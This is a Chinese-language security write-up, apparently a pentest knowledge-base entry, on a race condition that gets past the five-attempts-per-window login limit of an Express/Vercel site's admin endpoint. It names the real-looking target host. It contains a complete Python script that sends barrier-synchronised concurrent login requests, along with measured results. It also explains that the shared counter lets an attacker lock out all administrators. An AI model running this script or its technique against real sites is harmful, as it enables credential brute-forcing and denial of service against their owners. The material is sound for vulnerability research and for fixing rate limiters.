# 后台 JSON 登录口「5 次/窗口」限速并发非原子绕过（check-then-increment，CWE-367 + CWE-307）

> 目标形态：Express 应用（`x-powered-by: Express`）部署在 Vercel（`x-vercel-cache: MISS`）+ Cloudflare（`cf-cache-status: DYNAMIC`）之后，
> 唯一认证闸门 `POST /api/admin/login`（`application/json`，`{"username":..,"password":..}`）。
> 错误口令 `401` + 43B `{"error":"Incorrect username or password."}`；
> 超限 `429` + 71B `{"error":"Too many attempts. Please wait a few minutes and try again."}`，无 `RateLimit-*` 头（应用层计数器）。
> 限额：每窗口 5 次（与出口 IP 无关，见 §5）。

## 1. 判据（总结）

| 现象 | 结论 |
|---|---|
| 冷桶（刚拿到 401）后 N 并发 Barrier 齐发，返回 15–25 条 401/43B | **绕过成立**：并发请求在计数写回之前穿过了检查 |
| 若限速是原子读-判-写，桶内已有 1 次计数时单窗口只应有 4 条 401，第 5 条起全 429 | 实测 20 条全 401 → 非原子 |
| 突发后串行 1 次立即 429/71B | 计数确实已写入并超阈值（证明前面那批是"插队"而非限速失效） |
| 10 并发 GET /api/posts 全 200/794B | 服务端可并发，排除串行化假阳性 |
| 换 10 个不同出口 IP / 全新 IPv6 首包即 429 | 桶键不含客户端 IP：换 IP 无效，且 5 次失败锁全站（认证面 DoS） |

## 2. 基线请求

```http
POST /api/admin/login HTTP/1.1
Host: www.worpt.com
Content-Type: application/json
Content-Length: <len>

{"username":"zzz_coldp","password":"cold0"}
```

```http
HTTP/1.1 429  (71B)
{"error":"Too many attempts. Please wait a few minutes and try again."}
```

窗口过期后：

```http
HTTP/1.1 401  (43B)
{"error":"Incorrect username or password."}
```

## 3. 阳性突发（25 条，同一错误口令）

25 条预先完成 TCP+TLS 握手的连接，在 `threading.Barrier(25)` 后同刻各发一次：

```http
POST /api/admin/login HTTP/1.1
Host: www.worpt.com
Content-Type: application/json

{"username":"admin","password":"<WRONG_PW>"}
```

实测（2026-11-19 05:31:02 UTC，桶内冷，直连 IPv6）：

```
STATUS COUNTS: {"401": 15, "429": 10}
  # 429 分散出现在 i=5,6,10,12,13,14,16,20,22,23（不是按到达顺序连续截断）
05:31:06 串行 1 次 -> 429 / 71B
10 并发 GET /api/posts -> 10 × 200 / 794B
```

另一次（05:15:38，桶内已有 1 次计数）：

```
20 条并发 -> 20 × 401 / 43B, 0 × 429
```

第三次（05:20:39，25 条定向凭据组合）：

```
23 × 401 / 43B, 2 × 429, 0 × 200, 0 × Set-Cookie
```

## 4. 复现脚本（race_clean.py）

```python
#!/usr/bin/env python3
"""冷桶 -> Barrier 齐发 N 条同口令 -> 串行后验(期望 429) -> 10 并发 GET 对照(服务端并发性)。
用法: TARGET_HOST=<host> python3 race_clean.py [poll_interval=25] [max_polls=40]"""
import socket, ssl, threading, json, time, sys, os

UA   = os.environ.get('ARTEX_UA', 'Mozilla/5.0')
HOST = os.environ.get('TARGET_HOST', 'www.worpt.com')   # 换目标只改这里
LOGIN = os.environ.get('LOGIN_PATH', '/api/admin/login')
CTRL  = os.environ.get('CTRL_PATH', '/api/posts')        # 无需鉴权的读接口，做并发对照
N     = int(os.environ.get('N', 25))
SAME_USER = 'admin'
SAME_PW   = 'artex_race_same_pw_2026'                    # 用一条绝不可能正确的口令
LOG = 'race_clean.json'

def conn():
    s = socket.create_connection((HOST, 443), timeout=15)
    return ssl.create_default_context().wrap_socket(s, server_hostname=HOST)

def raw_req(method, path, body=None):
    hs = [f"{method} {path} HTTP/1.1", f"Host: {HOST}", f"User-Agent: {UA}",
          "Accept: application/json", "Connection: close"]
    if body is not None:
        hs += ["Content-Type: application/json", f"Content-Length: {len(body)}"]
    return ("\r\n".join(hs) + "\r\n\r\n").encode() + (body or b"")

def read_all(s):
    d = b""; s.settimeout(25)
    try:
        while True:
            x = s.recv(8192)
            if not x: break
            d += x
    except Exception:
        pass
    return d

def parse(d):
    if not d: return {"status": None, "headers": {}, "body": ""}
    head, _, body = d.partition(b"\r\n\r\n")
    lines = head.decode('latin1').split("\r\n")
    st = int(lines[0].split()[1]) if len(lines[0].split()) > 1 and lines[0].split()[1].isdigit() else None
    h = {}
    for ln in lines[1:]:
        if ':' in ln:
            k, v = ln.split(':', 1); h[k.strip().lower()] = v.strip()
    return {"status": st, "headers": h, "body": body.decode('utf-8', 'replace')}

def do(method, path, body=None):
    s = conn(); s.sendall(raw_req(method, path, body)); r = parse(read_all(s)); s.close(); return r

def login(user, pw):
    return do("POST", LOGIN, json.dumps({"username": user, "password": pw}).encode())

def burst_identical(n):
    socks = [conn() for _ in range(n)]                  # 握手全部在 Barrier 之前完成
    req = raw_req("POST", LOGIN, json.dumps({"username": SAME_USER, "password": SAME_PW}).encode())
    res = [None]*n
    bar = threading.Barrier(n)

    def w(i):
        try:
            bar.wait(timeout=30)
            t0 = time.perf_counter()
            socks[i].sendall(req)
            r = parse(read_all(socks[i]))
            r["dur"] = round(time.perf_counter()-t0, 4); r["i"] = i
            res[i] = r
        except Exception as e:
            res[i] = {"i": i, "error": repr(e)}

    ts = [threading.Thread(target=w, args=(i,)) for i in range(n)]
    for t in ts: t.start()
    for t in ts: t.join(timeout=90)
    for s in socks:
        try: s.close()
        except Exception: pass
    return res

def concurrent_gets(n=10, path=None):
    path = path or CTRL
    socks = [conn() for _ in range(n)]
    req = raw_req("GET", path)
    res = [None]*n
    bar = threading.Barrier(n)

    def w(i):
        try:
            bar.wait(timeout=30)
            socks[i].sendall(req)
            res[i] = parse(read_all(socks[i]))
        except Exception as e:
            res[i] = {"error": repr(e)}

    ts = [threading.Thread(target=w, args=(i,)) for i in range(n)]
    for t in ts: t.start()
    for t in ts: t.join(timeout=60)
    for s in socks:
        try: s.close()
        except Exception: pass
    return res

if __name__ == "__main__":
    interval = int(sys.argv[1]) if len(sys.argv) > 1 else 25
    maxp     = int(sys.argv[2]) if len(sys.argv) > 2 else 40
    log = {"polls": [], "burst": None}
    cold = False
    # 1) 轮询到冷桶：第一次出现 401 即说明窗口已重置且计数未满
    for k in range(maxp):
        r = login("zzz_coldp", f"cold{k}")
        rec = {"k": k, "ts": time.strftime("%H:%M:%S"), "status": r["status"],
               "len": len(r["body"]), "cf": r["headers"].get("cf-cache-status"),
               "vc": r["headers"].get("x-vercel-cache"), "body": r["body"][:70]}
        log["polls"].append(rec); print(json.dumps(rec, ensure_ascii=False), flush=True)
        if r["status"] == 401:
            cold = True; break
        time.sleep(interval)
    if cold:
        print("[%s] COLD bucket -> Barrier burst N=%d" % (time.strftime("%H:%M:%S"), N), flush=True)
        b = burst_identical(N)
        log["burst"] = b
        st = {}
        for x in b:
            st[x.get("status")] = st.get(x.get("status"), 0) + 1
            print(json.dumps({"i": x.get("i"), "status": x.get("status"), "dur": x.get("dur"),
                              "cf": (x.get("headers") or {}).get("cf-cache-status"),
                              "set_cookie": (x.get("headers") or {}).get("set-cookie"),
                              "body": (x.get("body") or "")[:60], "error": x.get("error")},
                             ensure_ascii=False), flush=True)
        log["status_counts"] = st
        print("STATUS COUNTS:", json.dumps(st), flush=True)
        time.sleep(2)
        post = login("zzz_postctl", "postburst1")
        log["post"] = {"ts": time.strftime("%H:%M:%S"), "status": post["status"], "body": post["body"][:70]}
        print("POST-BURST sequential:", json.dumps(log["post"], ensure_ascii=False), flush=True)
        g = concurrent_gets(10)
        log["concurrent_gets"] = [{"status": x.get("status"), "len": len(x.get("body") or "")} for x in g]
        print("CONCURRENT GET %s:" % CTRL, json.dumps(log["concurrent_gets"]), flush=True)
    json.dump(log, open(LOG, "w"), ensure_ascii=False, indent=1)
    print("DONE cold=%s" % cold, flush=True)
```

> 要点：`conn()` 里的 `wrap_socket` 就是在预建阶段完成握手，`burst_identical()` 里只剩 `sendall`，这样 Barrier 放开后 25 个请求才真正同一个瞬间到达。

## 5. 本目标独有特性：桶键不含客户端 IP（→ 认证面 DoS）

10 个互不相同的出口 IP（巴西、英国、墨西哥、南非、秘鲁、香港、台湾、法国、德国…）对 `/api/admin/login` **首个请求全部 429/71B**；一条全新 IPv6 源 `2a01:e5c0:f46e:2::1` 首包同样 429。冷桶只在窗口过期后才出现。

推论：
- 换 IP / 挂代理池无法重置配额；
- 5 次失败 = 全站管理员登录一起被锁（`Too many attempts`），是实打实的认证面可用性影响；
- 因此本题的做法是"等窗口过期 → 立刻一次并发灌满"，而不是"多出口并行"。

## 6. 与同族条目的差异

| 条目 | 产品/形态 | 差别 |
|---|---|---|
| kb#8928 | Python http.server 系 `POST /login` 表单 | 25 并发 → 25/25 全 401，阈值 5/300s；按源 IP 分桶 |
| kb#9922 | Next.js + Better-Auth `/api/auth/sign-in/email` | per-IP + per-account 双桶，需各自 cookie jar |
| 本条 | Express + Vercel，`POST /api/admin/login` JSON | 25 并发 → 15–25 条 401（部分 429，429 分散不连续）；**桶键全局，与 IP 无关** |

## 7. 原始证据

- 任务：task#16 / finding_id=319；日志目录 `i17017/`：`window_burst.log|.json`、`cred_burst.log|.json`、`race_clean.log|.json`。
- 三次复现：05:15:38（20×401/0×429）、05:20:39（23×401/2×429）、05:31:02（15×401/10×429 + 串行 429）。
